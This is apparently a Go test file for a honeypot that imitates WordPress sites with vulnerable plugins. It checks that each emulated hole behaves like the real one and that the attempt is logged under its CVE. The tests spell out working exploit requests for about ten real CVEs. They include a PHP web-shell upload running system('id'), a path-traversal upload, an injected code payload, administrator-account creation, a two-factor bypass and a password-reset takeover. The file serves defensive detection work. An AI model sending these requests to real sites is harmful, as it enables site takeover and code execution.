package web

import (
	"fmt"
	"net/http"
	"net/url"
	"regexp"
	"strings"
	"testing"

	"github.com/the-it-dept/honeypot/internal/event"
	"github.com/the-it-dept/honeypot/internal/svc"
)

// wpPlugged is an install that has a plugin, or one that has not.
func wpPlugged(t *testing.T, hole string, has bool) (*browser, *site) {
	t.Helper()
	for i := range 400 {
		m := machine(fmt.Sprint("plugged ", i), false)
		if !m.Story.HasOn("wordpress", 80) {
			continue
		}
		if s := newSite(svc.Deps{Machine: m}, false); (s.plugin(hole) != nil) == has {
			return openAs(t, m, 80), s
		}
	}
	t.Fatal("no install is like that")
	return nil, nil
}

func (b *browser) found(r *reply, pattern string) string {
	b.t.Helper()
	m := regexp.MustCompile(pattern).FindStringSubmatch(r.body)
	if m == nil {
		b.t.Fatalf("no %s in %s", pattern, r.body)
	}
	return m[1]
}

// Each hole leads where it leads in the real plugin, and leads nowhere on a blog that has not got it.
func TestPluginHoles(t *testing.T) {
	const ajax = "/wp-admin/admin-ajax.php"
	json := []string{"Content-Type", "application/json"}
	account := func(b *browser, _ *site) { // the visitor's own
		in := b.check(b.do("POST", "/wp-login.php", "log=zq7&pwd=Mine!8"), 302).cookie("wordpress_logged_in_")
		b.check(b.get("/wp-admin/plugin-install.php?tab=upload", in...), 200, "pluginzip")
	}
	for _, c := range []struct {
		hole, cve string
		try       func(b *browser, s *site) *reply
		then      func(b *browser, s *site)
	}{
		{"wp-file-manager", "CVE-2020-25213", func(b *browser, _ *site) *reply {
			form, h := fileForm("upload[]", "fm.php", "<?php system('id');", "cmd", "upload", "target", "l1_Lw", "reqid", "1")
			return b.do("POST", wpManager+"lib/php/connector.minimal.php", form, h...)
		}, func(b *browser, _ *site) {
			b.check(b.get(wpManager+"lib/files/fm.php"), 200, www)
			b.check(b.get(wpManager+"readme.txt"), 200, "Stable tag: 6.")
		}},
		{"ninja-forms-uploads", "CVE-2026-0740", func(b *browser, s *site) *reply {
			nonce := "0"
			if s.plugin("ninja-forms-uploads") != nil {
				b.check(b.get("/"), 200, "nfpluginsettings.js?ver=3.3.")
				nonce = b.found(b.check(b.do("POST", ajax, "action=nf_fu_get_new_nonce&field_id=4"), 200, `"success":true`), `"nonce":"([a-z0-9]+)"`)
			}
			form, h := fileForm("files-4", "image.jpg", "<?php system('id;pwd');", "action", "nf_fu_upload", "nonce", nonce, "form_id", "4", "field_id", "4", "image_jpg", "../../../../zq.php")
			return b.do("POST", ajax, form, h...)
		}, func(b *browser, _ *site) { b.check(b.get("/zq.php"), 200, www, root) }},
		{"suretriggers", "CVE-2025-3102", func(b *browser, _ *site) *reply {
			return b.do("POST", "/wp-json/sure-triggers/v1/automation/action", `{"integration":"WordPress","type_event":"create_user_if_not_exists","selected_options":{"user_email":"a@example.com","user_name":"zq7","password":"Mine!8"},"fields":[],"context":{}}`, json...)
		}, account},
		{"user-registration", "CVE-2026-1492", func(b *browser, s *site) *reply {
			if s.plugin("user-registration") != nil {
				page := b.check(b.get("/registration/"), 200)
				v := url.Values{"action": {"user_registration_user_form_submit"}, "security": {b.found(page, `"user_registration_form_data_save":"([a-f0-9]+)"`)}, "form_id": {b.found(page, `name="ur-user-form-id" value="(\d+)"`)},
					"form_data": {`[{"field_name":"user_login","value":"zq7"},{"field_name":"user_email","value":"a@example.com"},{"field_name":"user_pass","value":"Mine!8"}]`}}
				b.check(b.do("POST", ajax, v.Encode()), 200, `"success":true`)
				in := b.check(b.do("POST", "/wp-login.php", "log=zq7&pwd=Mine!8"), 302).cookie("wordpress_logged_in_")
				b.check(b.get("/wp-admin/plugin-install.php?tab=upload", in...), 403, "not allowed") // for now
			}
			return b.do("POST", ajax, url.Values{"action": {"user_registration_membership_register_member"}, "members_data": {`{"membership":"1","username":"zq7","role":"administrator"}`}}.Encode())
		}, account},
		{"sneeit", "CVE-2025-6389", func(b *browser, s *site) *reply {
			if s.plugin("sneeit") != nil {
				b.check(b.do("POST", ajax, `action=sneeit_articles_pagination&callback=var_dump&args=["zq"]`), 200, "array(1)", `string(2) "zq"`)
				b.check(b.do("POST", ajax, `action=sneeit_articles_pagination&callback=system&args="id"`), 200, www)
			}
			return b.do("POST", ajax, `action=sneeit_articles_pagination&callback=wp_insert_user&args={"user_login":"zq7","user_pass":"Mine!8","role":"administrator"}`)
		}, account},
		{"post-smtp", "CVE-2025-11833", func(b *browser, s *site) *reply {
			b.check(b.do("POST", "/wp-login.php?action=lostpassword", "user_login="+s.writers()[0]+"&redirect_to=&wp-submit=Get+New+Password"), 302, "checkemail=confirm")
			return b.get(fmt.Sprintf("/wp-login.php?action=lostpassword&page=postman_email_log&view=log&log_id=%d", s.firstMail()+1))
		}, func(b *browser, s *site) {
			mail := b.get(fmt.Sprintf("/wp-login.php?page=postman_email_log&view=log&log_id=%d", s.firstMail()+1))
			who, key := s.writers()[0], b.found(b.check(mail, 200, "your password, visit the following address:", "Username: "+s.writers()[0]), `key=(\w{20})`)
			b.check(b.get("/wp-login.php?login="+who+"&key="+key+"&action=rp"), 200, `name="rp_key" value="`+key)
			b.check(b.do("POST", "/wp-login.php?action=resetpass", "user_login="+who+"&rp_key=01234567890123456789&pass1=Mine!9&pass2=Mine!9"), 302, "invalidkey")
			b.check(b.do("POST", "/wp-login.php?action=resetpass", "user_login="+who+"&rp_key="+key+"&pass1=Mine!9&pass2=Mine!9"), 200, "Your password has been reset.")
			b.check(b.do("POST", "/wp-login.php", "log="+who+"&pwd=Mine!9"), 302)
		}},
		{"rank-math", "CVE-2020-11514", func(b *browser, _ *site) *reply {
			return b.do("POST", "/wp-json/rankmath/v1/updateMeta", `{"objectID":0,"objectType":"post","meta":{"rank_math_title":"zq"}}`, json...)
		}, func(b *browser, s *site) {
			b.check(b.get(s.plugin("rank-math").dir()+"readme.txt"), 200, "Rank Math", "Stable tag: 1.0.")
			b.check(b.get("/wp-json/"), 200, `rankmath\/v1`)
		}},
		{"bricks", "CVE-2024-25600", func(b *browser, s *site) *reply {
			nonce := "0"
			if s.plugin("bricks") != nil {
				nonce = b.found(b.check(b.get("/"), 200, "/wp-content/themes/bricks/"), `nonce":"([0-9a-z]+)`)
			}
			return b.do("POST", "/wp-json/bricks/v1/render_element", `{"postId":"1","nonce":"`+nonce+`","element":{"name":"container","settings":{"hasLoop":"true","query":{"useQueryEditor":true,"queryEditor":"ob_start();echo `+"`id`"+`;$output=ob_get_contents();ob_end_clean();throw new Exception($output);","objectType":"post"}}}}`, json...)
		}, func(b *browser, s *site) {
			b.check(b.get(s.plugin("bricks").dir()+"style.css"), 200, "Version: 1.")
		}},
		{"really-simple-security", "CVE-2024-10924", func(b *browser, s *site) *reply {
			if s.plugin("really-simple-security") != nil {
				b.found(b.get("/wp-login.php"), `"nonce":"([a-z0-9]+)"\}`)
			}
			return b.do("POST", "/?rest_route=/reallysimplessl/v1/two_fa/skip_onboarding", `{"user_id":1,"login_nonce":"133331337","redirect_to":"/wp-admin/"}`, json...)
		}, func(b *browser, _ *site) {
			in := b.check(b.do("POST", "/?rest_route=/reallysimplessl/v1/two_fa/skip_onboarding", `{"user_id":1,"login_nonce":"133331337","redirect_to":"/wp-admin/"}`, json...), 200, `"redirect_to":"\/wp-admin\/"`).cookie("wordpress_logged_in_")
			b.check(b.get("/wp-admin/profile.php", in...), 200, "Personal Options")
		}},
		{"king-addons", "CVE-2025-8489", func(b *browser, _ *site) *reply {
			return b.do("POST", ajax, "action=king_addons_user_register&username=zq7&email=a@example.com&password=Mine!8&user_role=administrator")
		}, account},
	} {
		t.Run(c.hole, func(t *testing.T) {
			b, s := wpPlugged(t, c.hole, true)
			r := c.try(b, s)
			if r.StatusCode != http.StatusOK || !r.tagged(c.cve) {
				t.Errorf("%d, tagged %v: %s", r.StatusCode, r.tagged(c.cve), r.body)
			}
			if c.hole == "bricks" && !strings.Contains(r.body, "Exception: uid=33") {
				t.Error(r.body)
			}
			for _, e := range r.of(event.Command) {
				if !strings.Contains(fmt.Sprint(e.Tags), c.cve) {
					t.Errorf("a command without the number: %+v", e)
				}
			}
			c.then(b, s)
			b, s = wpPlugged(t, c.hole, false)
			if r = c.try(b, s); r.StatusCode == http.StatusOK && len(r.body) > 0 && !strings.Contains(r.body, "Log In") {
				t.Errorf("where it is not: %d %s", r.StatusCode, r.body)
			}
			if !r.tagged(c.cve) {
				t.Error("not recorded where it is not")
			}
		})
	}
}

// Somebody who may only read gets no further than his own page, and a wrong name has no password to lose.
func TestForgotten(t *testing.T) {
	b, _ := wpPlugged(t, "post-smtp", false)
	b.check(b.get("/wp-login.php?action=lostpassword"), 200, "Get New Password")
	b.check(b.do("POST", "/wp-login.php?action=lostpassword", "user_login=no-such-user"), 200, "There is no account")
	b.check(b.get("/wp-login.php?checkemail=confirm"), 200, "Check your email", "user_pass")
}
